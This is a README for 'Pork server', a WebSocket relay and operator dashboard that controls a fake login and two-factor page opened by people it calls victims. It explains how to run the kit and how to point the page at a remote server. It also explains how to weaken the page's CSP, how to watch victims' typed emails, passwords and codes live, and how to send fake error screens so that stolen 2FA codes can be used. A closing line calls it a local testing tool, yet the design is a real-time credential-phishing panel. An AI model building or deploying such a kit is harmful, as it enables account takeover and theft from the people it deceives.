# Pork server

A tiny Node.js WebSocket relay + browser dashboard for driving the
`pork-login-2fa.html` page from a central controller.

```
pork-server/
├── package.json
├── server.js
├── README.md
└── public/
    ├── pork.js          ← loaded by the victim page
    ├── dashboard.html   ← open this to control connected victims
    └── pork-login-2fa.html   (you drop your HTML in here)
```

## Run

```
cd pork-server
npm install
npm start      # listens on http://localhost:8080
```

- Victim page:  http://localhost:8080/pork-login-2fa.html
- Dashboard:    http://localhost:8080/dashboard

Open the victim page in one tab/device, the dashboard in another. The dashboard
shows every connected victim, their current screen, and what they've typed into
the email/password/code fields. Press any button on the dashboard and the
command is routed through the server and executed on that victim.

You can also select **"Broadcast to all"** in the sidebar to send a command to
every connected victim at once.

## Hooking up the HTML

The `pork-login-2fa.html` file already ends with `<script src="pork.js"></script>`,
so dropping the HTML into `public/` next to `pork.js` is all you need.

By default `pork.js` talks to the same host the HTML was served from. To point
it elsewhere, add this **before** the `<script src="pork.js">` line:

```html
<script>window.PORK_SERVER = "ws://your-server:8080";</script>
```

### CSP note

The HTML has a strict `<meta http-equiv="content-security-policy">` tag near the
top. If the browser blocks `pork.js` or the WebSocket connection, loosen those
two directives in that meta tag:

- `script-src 'self' 'unsafe-inline' data:`
- `connect-src 'self' ws: wss:`

Or simply delete the CSP `<meta>` tag during testing.

## Actions the dashboard sends

| Button                                     | Action name              | Calls on the page         |
| ------------------------------------------ | ------------------------ | ------------------------- |
| Show login page                            | `show_credentials`       | `showCredentials()`       |
| Show "Incorrect email or password"         | `show_login_error`       | `showLoginError()`        |
| Clear login error                          | `clear_login_error`      | `clearLoginError()`       |
| Show / hide login spinner                  | `set_login_loading`      | `setLoginLoading(on)`     |
| Authenticator                              | `show_2fa_auth`          | `showAuthenticator()`     |
| SMS                                        | `show_2fa_sms`           | `showSMS()`               |
| Authenticator (block suspicious login)     | `show_2fa_block_auth`    | `showBlockAuthenticator()`|
| SMS (block suspicious login)               | `show_2fa_block_sms`     | `showBlockSMS()`          |
| Show "Expired or incorrect code"           | `show_2fa_error`         | `show2FAError()`          |
| Show "Enter all 6 digits"                  | `show_2fa_incomplete`    | `show2FAIncomplete()`     |
| Clear 2FA error                            | `clear_2fa_error`        | `clear2FAError()`         |
| Show / hide 2FA spinner                    | `set_2fa_loading`        | `set2FALoading(on)`       |
| Check / uncheck "Remember device"          | `set_remember_device`    | `setRememberDevice(bool)` |
| Reload victim page                         | `reload`                 | `location.reload()`       |

Both "custom" inputs let you send any text as the error message instead of the
built-in default.

## Events the victim sends back

- `credentials_submitted` — `{ email, password }`
- `2fa_submitted`         — `{ code }`
- `2fa_resend_requested`  — no payload

Everything the user types into the three fields is also streamed as live status
to the dashboard in near real time.

## Scope

This is for private, local testing / demo rigs only. There's **no auth** on the
relay — anyone who can reach the server can connect either role. Run it behind
a VPN, on localhost, or wrap it with your own auth before exposing it.
